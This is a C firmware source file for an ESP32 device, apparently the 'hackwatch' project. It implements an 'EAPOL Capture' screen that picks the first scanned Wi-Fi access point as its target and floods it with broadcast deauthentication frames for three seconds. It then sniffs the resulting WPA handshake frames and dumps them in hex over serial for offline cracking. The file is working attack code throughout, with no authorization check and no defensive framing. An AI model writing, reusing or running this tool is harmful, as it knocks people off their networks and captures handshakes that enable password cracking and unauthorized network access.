#include "tile-capture.h"

#include <string.h>
#include <stdio.h>

#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

#include "esp_wifi.h"
#include "esp_wifi_types.h"

#include "ui/ui.h"
#include "ui/label.h"
#include "ui/button.h"
#include "ui/modal.h"

#include "../wifi/wifi.h"

#undef TAG
#define TAG "[tile::capture]"

/* ---- Constants ------------------------------------------------------- */

#define MAX_EAPOL_FRAMES   4
#define EAPOL_PAYLOAD_MAX  256

/* Public accessors - bodies at end of file. */
const uint8_t *hackwatch_capture_get_bssid(void);
int  hackwatch_capture_get_frame_count(void);
int  hackwatch_capture_get_frame_len(int slot);
const uint8_t *hackwatch_capture_get_frame_data(int slot);
uint32_t hackwatch_capture_get_timestamp_ms(void);

/* ---- Live capture state --------------------------------------------- */

typedef struct {
  uint8_t  bssid[6];
  uint8_t  sta_mac[6];
  uint16_t frame_count;
  uint32_t timestamp_ms;
  uint16_t payload_len[MAX_EAPOL_FRAMES];
  uint8_t  payload[MAX_EAPOL_FRAMES][EAPOL_PAYLOAD_MAX];
} hackwatch_capture_frame_t;

static hackwatch_capture_frame_t g_capture;
static bool g_capture_active = false;
static bool g_deauth_active  = false;

/* ---- Display widgets ------------------------------------------------ */

static tile_t         capture_tile;
static widget_label_t capture_title_lbl;
static widget_label_t capture_target_lbl;
static widget_label_t capture_status_lbl;
static widget_label_t capture_count_lbl;
static widget_button_t capture_pick_btn;
static widget_button_t capture_deauth_btn;
static widget_button_t capture_save_btn;

static char psz_status[32];
static char psz_count[16];
static char psz_target[64];

/* Selected target - first AP in the current scan list. */
static wifi_ap_t *capture_target = NULL;

/* ---- Deauth burst (3 sec, 60 frames) ------------------------------- */

static void deauth_loop_task(void *arg)
{
  if (capture_target == NULL) {
    g_deauth_active = false;
    vTaskDelete(NULL);
    return;
  }
  uint8_t pkt[26] = {0};
  pkt[0] = 0xC0; /* frame ctrl: deauth */
  for (int i = 0; i < 6; i++) {
    pkt[4 + i]  = 0xFF;
    pkt[10 + i] = capture_target->bssid[i];
    pkt[16 + i] = capture_target->bssid[i];
  }
  pkt[24] = 0x07; /* reason 7: class 3 frame from nonassociated STA */
  uint16_t seq = 0;
  uint32_t t0 = xTaskGetTickCount() * portTICK_PERIOD_MS;
  while (((xTaskGetTickCount() * portTICK_PERIOD_MS) - t0) < 3000) {
    pkt[22] = (seq & 0x0F) << 4;
    pkt[23] = (seq & 0xFF0) >> 4;
    seq = (seq + 1) & 0x0FFF;
    esp_wifi_80211_tx(WIFI_IF_STA, pkt, 26, false);
    vTaskDelay(pdMS_TO_TICKS(50));
  }
  g_deauth_active = false;
  vTaskDelete(NULL);
}

/* ---- Promiscuous callback: detect and stash EAPOL data frames -------- */

static bool frame_is_eapol(const uint8_t *frame, int len)
{
  if (len < 26) return false;
  uint8_t type = (frame[0] & 0x0C) >> 2;
  if (type != 0x02) return false; /* not a data frame */
  /* EAPOL ethertype 0x888e sits in the LLC/SNAP header */
  for (int off = 24; off <= len - 2; off++) {
    if (frame[off] == 0x88 && frame[off + 1] == 0x8E) return true;
  }
  return false;
}

static void capture_pkt_cb(wifi_promiscuous_pkt_t *pkt)
{
  if (!g_capture_active || capture_target == NULL) return;
  const uint8_t *frame = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len <= 0 || len > EAPOL_PAYLOAD_MAX) return;
  if (!frame_is_eapol(frame, len)) return;

  int slot = g_capture.frame_count;
  if (slot >= MAX_EAPOL_FRAMES) return;
  g_capture.payload_len[slot] = len;
  memcpy(g_capture.payload[slot], frame, len);
  g_capture.frame_count++;
  g_capture.timestamp_ms = xTaskGetTickCount() * portTICK_PERIOD_MS;

  snprintf(psz_count, sizeof(psz_count), "%u / 4", (unsigned)g_capture.frame_count);
  widget_label_set_text(&capture_count_lbl, psz_count);
}

/* ---- UI helpers ----------------------------------------------------- */

static void refresh_status_widgets(void)
{
  if (capture_target) {
    snprintf(psz_target, sizeof(psz_target), "%s ch=%d", capture_target->essid, capture_target->channel);
  } else {
    snprintf(psz_target, sizeof(psz_target), "no target");
  }
  if (!g_capture_active) {
    snprintf(psz_count, sizeof(psz_count), "0 / 4");
    snprintf(psz_status, sizeof(psz_status), "Idle");
  } else {
    snprintf(psz_status, sizeof(psz_status), "Listening");
  }
  widget_label_set_text(&capture_target_lbl, psz_target);
  widget_label_set_text(&capture_status_lbl, psz_status);
  widget_label_set_text(&capture_count_lbl, psz_count);
}

static void clear_capture_state(void)
{
  memset(&g_capture, 0, sizeof(g_capture));
  if (capture_target) memcpy(g_capture.bssid, capture_target->bssid, 6);
  refresh_status_widgets();
}

/* ---- Tile event handler -------------------------------------------- */

int capture_tile_event_handler(tile_t *p_tile, tile_event_t event, int x, int y, int velocity)
{
  (void)p_tile; (void)x; (void)y; (void)velocity;
  switch (event) {
    case TE_ENTER:
      wifi_set_sniffer_handler(capture_pkt_cb);
      refresh_status_widgets();
      break;
    case TE_EXIT:
      wifi_set_sniffer_handler(NULL);
      g_capture_active = false;
      break;
    default:
      break;
  }
  return TE_PROCESSED;
}

/* ---- Buttons -------------------------------------------------------- */

int capture_pick_btn_onclick(widget_t *p_widget)
{
  /* Run a scan, then take the first AP in g_wifi_ctrl.ap_list as target. */
  wifi_set_mode(WIFI_SCANNER);

  wifi_ap_t *ap = wifi_aplist_enum_first(&g_wifi_ctrl.ap_list);
  if (ap != NULL) {
    capture_target = ap;
    clear_capture_state();
    widget_label_set_text(&capture_status_lbl, "Target set");
  } else {
    widget_label_set_text(&capture_status_lbl, "Run Scan first");
  }
  return TE_PROCESSED;
}

int capture_deauth_btn_onclick(widget_t *p_widget)
{
  if (capture_target == NULL) {
    widget_label_set_text(&capture_status_lbl, "No target");
    return TE_ERROR;
  }
  if (!g_capture_active) {
    clear_capture_state();
    g_capture_active = true;
    wifi_set_mode(WIFI_SNIFFER);
    esp_wifi_set_channel(capture_target->channel, 0);
    widget_label_set_text(&capture_status_lbl, "Listening");
  } else {
    widget_label_set_text(&capture_status_lbl, "Listening");
  }
  if (!g_deauth_active) {
    g_deauth_active = true;
    xTaskCreate(deauth_loop_task, "hc_deauth", 2048, NULL, 4, NULL);
    widget_label_set_text(&capture_status_lbl, "Deauthing");
  }
  return TE_PROCESSED;
}

int capture_save_btn_onclick(widget_t *p_widget)
{
  if (g_capture.frame_count < 1) {
    widget_label_set_text(&capture_status_lbl, "Nothing to save");
    return TE_ERROR;
  }
  /* Dump EAPOL frames in hex to serial so the user can pipe them to a
     pcap binary offline. */
  printf("[HCAP] bssid=%02x:%02x:%02x:%02x:%02x:%02x n=%u\n",
         g_capture.bssid[0], g_capture.bssid[1], g_capture.bssid[2],
         g_capture.bssid[3], g_capture.bssid[4], g_capture.bssid[5],
         (unsigned)g_capture.frame_count);
  for (int i = 0; i < g_capture.frame_count && i < MAX_EAPOL_FRAMES; i++) {
    printf("[HCAP] f%u len=%u\n", (unsigned)i, (unsigned)g_capture.payload_len[i]);
    for (int b = 0; b < g_capture.payload_len[i]; b++) {
      printf("%02x", g_capture.payload[i][b]);
      if ((b + 1) % 16 == 0) printf("\n");
    }
    printf("\n");
  }
  widget_label_set_text(&capture_status_lbl, "Dumped");
  return TE_PROCESSED;
}

/* ---- Init ----------------------------------------------------------- */

tile_t *tile_capture_init(void)
{
  tile_init(&capture_tile, NULL);
  tile_set_event_handler(&capture_tile, capture_tile_event_handler);

  widget_label_init(&capture_title_lbl,   &capture_tile, 3,   3,  200, 28, "EAPOL Capture");
  widget_label_init(&capture_target_lbl,  &capture_tile, 3,  34,  200, 18, "no target");
  widget_label_init(&capture_status_lbl,  &capture_tile, 3,  56,  200, 18, "Idle");
  widget_label_init(&capture_count_lbl,   &capture_tile, 3,  78,  200, 18, "0 / 4");

  widget_button_init(&capture_pick_btn,   &capture_tile,   3, 110,  80, 32, "Pick AP");
  widget_button_init(&capture_deauth_btn, &capture_tile,  91, 110,  80, 32, "Deauth");
  widget_button_init(&capture_save_btn,   &capture_tile, 179, 110,  60, 32, "Save");

  widget_button_set_handler(&capture_pick_btn,   capture_pick_btn_onclick);
  widget_button_set_handler(&capture_deauth_btn, capture_deauth_btn_onclick);
  widget_button_set_handler(&capture_save_btn,   capture_save_btn_onclick);

  refresh_status_widgets();

  return &capture_tile;
}

/* === Accessors ====================================================== */

const uint8_t *hackwatch_capture_get_bssid(void)
{
  return g_capture.bssid;
}

int hackwatch_capture_get_frame_count(void)
{
  return g_capture.frame_count;
}

int hackwatch_capture_get_frame_len(int slot)
{
  if (slot < 0 || slot >= g_capture.frame_count) return 0;
  return g_capture.payload_len[slot];
}

const uint8_t *hackwatch_capture_get_frame_data(int slot)
{
  if (slot < 0 || slot >= g_capture.frame_count) return NULL;
  return g_capture.payload[slot];
}

uint32_t hackwatch_capture_get_timestamp_ms(void)
{
  return g_capture.timestamp_ms;
}
